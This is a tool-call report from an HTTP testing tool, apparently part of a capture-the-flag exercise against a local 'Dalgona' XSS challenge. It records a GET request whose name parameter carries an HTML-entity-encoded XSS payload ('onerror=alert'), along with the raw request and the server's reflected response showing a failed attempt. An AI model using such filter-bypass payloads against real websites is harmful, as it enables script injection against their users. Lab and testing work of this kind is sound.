# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: test_html_entity_bypass
- **Call ID**: 3EfPUNks1hiacWzjJPTWnCCoCQO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=x onerror=alert&#x28;&#x27;XSS&#x27;&#x29;
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32866/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32866/page)
[info] request packet (244 bytes):
GET /page?name=x+onerror%3Dalert&%23x28%3B=&%23x27%3BXSS=&%23x27%3B=&%23x29%3B= HTTP/1.1
Host: 127.0.0.1:32866
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32866 is open
[info] dns: 392ns, connect: 250.59µs, server: 202.618852ms, total: 203.497248ms
[info] response: HTTP/1.0 200 OK (body size: 911)
[info] request packet [size:244] saved to /home/djx/yakit-projects/temp/http-request-181480943.txt
[info] response packet [size:1087] saved to /home/djx/yakit-projects/temp/http-response-1219668067.txt
[info] response packet (1087 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 09:51:05 GMT
Content-Length: 911


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x onerror=alert">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
